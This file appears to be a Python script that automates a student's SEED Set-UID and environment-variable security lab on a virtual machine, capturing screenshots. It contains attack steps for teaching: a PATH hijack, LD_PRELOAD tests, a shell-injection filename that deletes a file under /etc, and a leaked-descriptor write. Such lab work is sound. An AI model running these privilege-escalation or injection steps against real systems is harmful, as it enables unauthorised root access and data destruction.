# -*- coding: utf-8 -*-
"""
run_netsec_exp1.py —— 网络攻击与防御实验一（Environment Variable and Set-UID Lab）
================================================================================

时间   : 2026-11-17
原因   : 网络攻防课程实验一需按模板要求，在 SEED 虚拟机中以「学号后三位 161」为身份目录
         逐 Task 实操并截图；截图须包含日期与含 161 的路径。
结果   : 截图位于 screenshots/netsec1/；报告写入 实验报告模板.docx 的实验一部分。

身份约定
--------
学号 20241120161 → 后三位 161 → 目录 /home/seed/161/exp1 … exp5
攻击关键数据统一带 161：SEED161、/etc/seed161_important、/tmp/sh161、用户 student161。

分阶段执行（避免一次跑太久）
----------------------------
    python script/run_netsec_exp1.py a     # Task 1 ~ 4
    python script/run_netsec_exp1.py b     # Task 5 ~ 6
    python script/run_netsec_exp1.py c     # Task 7 ~ 9
    python script/run_netsec_exp1.py all   # 全部

截图行数预算：默认字号 21 行 x 77 列；必要时 zoom_to(1) 得 25 行 x 91 列。
"""
from __future__ import annotations

import os
import sys

_HERE = os.path.dirname(os.path.abspath(__file__))
_ROOT = os.path.dirname(_HERE)
sys.path.insert(0, _HERE)

import vmshot  # noqa: E402
from seed_sh import SSH  # noqa: E402

SRC = os.path.join(_HERE, "netsec_sources")
EXP = "/home/seed/161/exp1"
EXTRA = ["myprintenv_p.c", "myenv_e.c", "system_env.c", "foo.c", "lsprog.c",
         "ls", "mylib.c", "myprog.c", "catall.c", "catall_exec.c"]


def setup_vm():
    s = SSH()
    s.run("mkdir -p /home/seed/161/exp1 /home/seed/161/exp2 /home/seed/161/exp3 "
          "/home/seed/161/exp4 /home/seed/161/exp5")
    s.run("cd %s && cp /home/seed/161/exp1/env_labsetup.zip . && unzip -oq env_labsetup.zip && cp Labsetup/*.c . && rm -f Labsetup/.cap_leak.c.swp" % EXP)
    for name in EXTRA:
        s.put(os.path.join(SRC, name), "%s/%s" % (EXP, name))
    s.run("chmod +x %s/ls" % EXP)
    s.close()


def phase_a():
    """Task 1 ~ Task 4：环境变量基础、fork 继承、execve、system()"""
    lab = vmshot.Lab(maximize=True, cwd=EXP)
    try:
        # 身份目录
        lab.run("clear")
        lab.run("cd ~/161 && ls -l", settle=1.2)
        lab.run("ls exp1", settle=1.0)
        lab.shot("netsec1/01-identity")

        # Task 1：printenv / export / unset（长行折行，用 25 行档）
        lab.zoom_to(1)
        lab.run("clear")
        lab.run("cd ~/161/exp1", settle=0.8)
        lab.run("printenv | grep -v '^LS_COLORS=' | head -8", settle=1.2)
        lab.run("printenv | wc -l", settle=0.8)
        lab.run("printenv PWD", settle=0.8)
        lab.run("printenv HOME", settle=0.8)
        lab.shot("netsec1/02-task1-printenv")
        lab.zoom_to(0)

        lab.run("clear")
        lab.run('export SEED161="hello-from-161"', settle=0.8)
        lab.run("printenv SEED161", settle=0.8)
        lab.run("env | grep SEED161", settle=0.8)
        lab.run("unset SEED161", settle=0.8)
        lab.run('printenv SEED161 || echo "SEED161 has been unset"', settle=0.9)
        lab.shot("netsec1/03-task1-export-unset")

        # Task 2：fork 继承
        lab.run("clear")
        lab.run("grep -n 'printenv();' myprintenv.c myprintenv_p.c", settle=1.2)
        lab.shot("netsec1/04-task2-diff")

        lab.run("clear")
        lab.run("gcc myprintenv.c -o myprintenv", settle=1.6)
        lab.run("gcc myprintenv_p.c -o myprintenv_p", settle=1.6)
        lab.run("./myprintenv > child_env.txt", settle=1.0)
        lab.run("./myprintenv_p > parent_env.txt", settle=1.0)
        lab.run("diff child_env.txt parent_env.txt", settle=1.1)
        lab.run("diff <(grep -v '^_=' child_env.txt) <(grep -v '^_=' parent_env.txt) "
                "&& echo \"ignoring _ : two files are identical\"", settle=1.2)
        lab.run("wc -l child_env.txt parent_env.txt", settle=0.9)
        lab.shot("netsec1/05-task2-fork")

        # Task 3：execve
        lab.run("clear")
        lab.run("gcc myenv.c -o myenv_null", settle=1.5)
        lab.run("gcc myenv_e.c -o myenv_env", settle=1.5)
        lab.run('echo "== execve(...,NULL): total lines =="', settle=0.8)
        lab.run("./myenv_null | wc -l", settle=0.9)
        lab.run('echo "== execve(...,environ): first 6 lines =="', settle=0.8)
        lab.run("./myenv_env | head -6", settle=1.0)
        lab.shot("netsec1/06-task3-execve")

        # Task 4：system()
        lab.run("clear")
        lab.run("gcc system_env.c -o system_env", settle=1.5)
        lab.run('echo "== system(): total lines =="', settle=0.8)
        lab.run("./system_env | wc -l", settle=0.9)
        lab.run('echo "== first 6 lines =="', settle=0.8)
        lab.run("./system_env | head -6", settle=1.0)
        lab.shot("netsec1/07-task4-system")
    finally:
        lab.close()


def phase_b():
    """Task 5 ~ Task 6：Set-UID 程序的环境变量继承、PATH 劫持"""
    lab = vmshot.Lab(maximize=True, cwd=EXP)
    try:
        # Task 5：Set-UID 程序的环境变量
        lab.run("clear")
        lab.run("cd ~/161/exp1", settle=0.8)
        lab.run("gcc foo.c -o foo", settle=1.5)
        lab.run("sudo chown root foo", settle=0.9)
        lab.run("sudo chmod 4755 foo", settle=0.9)
        lab.run("ls -l foo", settle=0.9)
        lab.shot("netsec1/08-task5-foo-suid")

        lab.run("clear")
        lab.run("export PATH=/home/seed/161/exp1:$PATH", settle=0.9)
        lab.run("export LD_LIBRARY_PATH=/home/seed/161/exp1", settle=0.9)
        lab.run("export SEED161=custom-value-161", settle=0.9)
        lab.run("./foo | grep -E '^(PATH|SEED161)='", settle=1.1)
        lab.run('./foo | grep -c LD_LIBRARY_PATH || echo "LD_LIBRARY_PATH not inherited (count 0)"', settle=1.1)
        lab.shot("netsec1/09-task5-inherit")
        lab.run("export PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin", settle=0.8)

        # Task 6：PATH 劫持
        # 6-1：恶意 ls 的内容 + 把 /bin/sh 换成不丢权限的 zsh
        lab.run("clear")
        lab.run("cat ls", settle=1.0)
        lab.run("sudo ln -sf /bin/zsh /bin/sh", settle=1.0)
        lab.run("/bin/ls -l /bin/sh", settle=0.8)
        lab.shot("netsec1/10-task6-script")

        # 6-2：编译 Set-UID 受害者程序
        lab.run("clear")
        lab.run("gcc lsprog.c -o lsprog", settle=1.8)
        lab.run("sudo chown root lsprog", settle=0.9)
        lab.run("sudo chmod 4755 lsprog", settle=0.9)
        lab.run("/bin/ls -l lsprog", settle=0.9)
        lab.shot("netsec1/11-task6-setup")

        # 6-3：劫持 PATH 触发恶意 ls
        lab.run("clear")
        lab.run("export PATH=/home/seed/161/exp1:$PATH", settle=0.9)
        lab.run("./lsprog", settle=1.8)
        lab.run("cat pwned_161.txt", settle=0.9)
        lab.run("/bin/ls -l pwned_161.txt", settle=0.9)
        lab.shot("netsec1/12-task6-attack")
        lab.run("export PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin", settle=0.8)
    finally:
        lab.close()

    s = SSH()
    s.run("sudo ln -sf /bin/dash /bin/sh")
    s.close()


def phase_c():
    """Task 7 ~ Task 9：LD_PRELOAD、system 与 execve 对比、能力泄漏"""
    lab = vmshot.Lab(maximize=True, cwd=EXP)
    try:
        # Task 7：LD_PRELOAD
        lab.run("clear")
        lab.run("cd ~/161/exp1", settle=0.8)
        lab.run("gcc -fPIC -g -c mylib.c", settle=1.3)
        lab.run("gcc -shared -o libmylib.so.1.0.1 mylib.o -lc", settle=1.3)
        lab.run("gcc myprog.c -o myprog", settle=1.3)
        lab.run("export LD_PRELOAD=$PWD/libmylib.so.1.0.1", settle=0.8)
        lab.run('echo "== case 1: normal program + normal user =="', settle=0.8)
        lab.run("./myprog", settle=1.2)
        lab.shot("netsec1/13-task7-normal")

        lab.run("clear")
        lab.run("unset LD_PRELOAD", settle=0.6)
        lab.run("sudo chown root myprog && sudo chmod 4755 myprog", settle=1.0)
        lab.run("/bin/ls -l myprog libmylib.so.1.0.1", settle=0.9)
        lab.run("export LD_PRELOAD=$PWD/libmylib.so.1.0.1", settle=0.8)
        lab.run('echo "== case 2: Set-UID root + seed user (no message, about 1s) =="', settle=0.8)
        lab.run("time -p ./myprog", settle=2.0)
        lab.run('echo "== case 3: export LD_PRELOAD in root account =="', settle=0.8)
        lab.run("sudo -s", settle=1.5)
        lab.run("export LD_PRELOAD=/home/seed/161/exp1/libmylib.so.1.0.1", settle=0.9)
        lab.run("./myprog", settle=1.2)
        lab.run("exit", settle=1.3)
        lab.shot("netsec1/14-task7-suid-root")

        lab.run("clear")
        lab.run("unset LD_PRELOAD", settle=0.6)
        lab.run("sudo chown student161 myprog && sudo chmod 4755 myprog", settle=1.0)
        lab.run("/bin/ls -l myprog", settle=0.9)
        lab.run("export LD_PRELOAD=$PWD/libmylib.so.1.0.1", settle=0.8)
        lab.run('echo "== case 4: Set-UID(student161) + run as seed =="', settle=0.8)
        lab.run('./myprog; echo "done (no output means not hijacked)"', settle=1.8)
        lab.run('echo "== case 5: run as owner student161 =="', settle=0.8)
        lab.run("sudo -u student161 bash -c 'cd /home/seed/161/exp1 && "
                "export LD_PRELOAD=/home/seed/161/exp1/libmylib.so.1.0.1 && ./myprog'", settle=1.8)
        lab.run('echo "(case 4: no output; case 5: hijacked since no privilege change)"', settle=0.8)
        lab.shot("netsec1/15-task7-suid-user")

        # Task 8：system() vs execve()（需要 zsh 才能保住 root 权限）
        s = SSH()
        s.run("sudo ln -sf /bin/zsh /bin/sh")
        s.close()

        lab.run("clear")
        lab.run("sudo touch /etc/seed161_important && sudo chmod 644 /etc/seed161_important", settle=1.0)
        lab.run("gcc catall.c -o catall", settle=1.5)
        lab.run("sudo chown root catall && sudo chmod 4755 catall", settle=1.0)
        lab.run("/bin/ls -l catall /etc/seed161_important", settle=0.9)
        lab.run('echo "== attack: inject ; rm into the file name =="', settle=0.8)
        lab.run('./catall "/etc/seed161_important; rm /etc/seed161_important"', settle=1.6)
        lab.run("/bin/ls -l /etc/seed161_important", settle=1.0)
        lab.shot("netsec1/16-task8-system")

        lab.run("clear")
        lab.run("gcc catall_exec.c -o catall_exec", settle=1.5)
        lab.run("sudo chown root catall_exec && sudo chmod 4755 catall_exec", settle=1.0)
        lab.run("sudo touch /etc/seed161_important && sudo chmod 644 /etc/seed161_important", settle=1.0)
        lab.run('echo "== same attack, with execve =="', settle=0.8)
        lab.run('./catall_exec "/etc/seed161_important; rm /etc/seed161_important"', settle=1.6)
        lab.run("/bin/ls -l /etc/seed161_important", settle=1.0)
        lab.shot("netsec1/17-task8-execve")

        # Task 9 需要普通 shell 直接写已打开的 fd，先把 /bin/sh 恢复为 dash
        s = SSH()
        s.run("sudo ln -sf /bin/dash /bin/sh")
        s.close()

        # Task 9：capability leaking
        lab.run("clear")
        lab.run("sudo touch /etc/zzz && sudo chmod 644 /etc/zzz", settle=1.0)
        lab.run("gcc cap_leak.c -o cap_leak", settle=1.5)
        lab.run("sudo chown root cap_leak && sudo chmod 4755 cap_leak", settle=1.0)
        lab.run("/bin/ls -l cap_leak /etc/zzz", settle=0.9)
        lab.run("./cap_leak", settle=1.6)
        lab.run('echo "hacked by 161" >&3', settle=1.0)
        lab.run("exit", settle=1.2)
        lab.run('echo "== /etc/zzz written as a normal user =="', settle=0.8)
        lab.run("cat /etc/zzz", settle=0.9)
        lab.shot("netsec1/18-task9-capleak")
    finally:
        lab.close()

    s = SSH()
    s.run("sudo ln -sf /bin/dash /bin/sh")
    s.run("sudo rm -f /tmp/sh161")
    s.close()


def main():
    os.makedirs(os.path.join(_ROOT, "screenshots", "netsec1"), exist_ok=True)
    setup_vm()
    phase = (sys.argv[1] if len(sys.argv) > 1 else "all").lower()
    if phase in ("a", "all"):
        phase_a()
    if phase in ("b", "all"):
        phase_b()
    if phase in ("c", "all"):
        phase_c()
    print("[done] phase %s" % phase)


if __name__ == "__main__":
    main()
